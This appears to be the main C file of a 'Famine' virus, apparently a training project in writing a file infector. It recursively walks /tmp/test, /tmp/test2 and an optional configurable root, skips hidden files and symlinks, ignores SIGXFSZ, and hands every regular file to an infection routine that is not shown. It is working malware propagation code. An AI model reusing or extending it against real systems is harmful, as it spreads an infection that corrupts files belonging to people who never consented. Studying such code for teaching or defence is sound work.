#include "famine.h"

#include <dirent.h>
#include <fcntl.h>
#include <signal.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static const char	*g_targets[] = {
	"/tmp/test",
	"/tmp/test2",
};

static int	famine_walk_dirfd(int dirfd, int recursive)
{
	DIR				*dir;
	struct dirent			*entry;
	struct stat			st;

	dir = fdopendir(dirfd);
	if (!dir)
	{
		close(dirfd);
		return (0);
	}
	while ((entry = readdir(dir)) != NULL)
	{
		if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, ".."))
			continue;
		if (entry->d_name[0] == '.')
			continue;
		if (fstatat(dirfd, entry->d_name, &st, AT_SYMLINK_NOFOLLOW) != 0)
			continue;
		if (S_ISREG(st.st_mode))
			famine_infect_at(dirfd, entry->d_name);
		else if (recursive && S_ISDIR(st.st_mode))
		{
			int	subfd;

			subfd = openat(dirfd, entry->d_name,
					O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
			if (subfd >= 0)
				famine_walk_dirfd(subfd, recursive);
		}
	}
	closedir(dir);
	return (0);
}

static int	famine_walk_path(const char *path, int recursive)
{
	int	dirfd;

	dirfd = open(path, O_RDONLY | O_DIRECTORY | O_NOFOLLOW | O_CLOEXEC);
	if (dirfd < 0)
		return (0);
	return (famine_walk_dirfd(dirfd, recursive));
}

int	main(void)
{
	size_t		i;
	const char	*bonus_root;
	int		recursive;

	signal(SIGXFSZ, SIG_IGN);
	if (!famine_bonus_cond_ok())
		return (0);
	recursive = famine_bonus_enabled();
	i = 0;
	while (i < sizeof(g_targets) / sizeof(g_targets[0]))
	{
		famine_walk_path(g_targets[i], recursive);
		i++;
	}
	bonus_root = famine_bonus_root();
	if (bonus_root && bonus_root[0])
		famine_walk_path(bonus_root, 1);
	return (0);
}
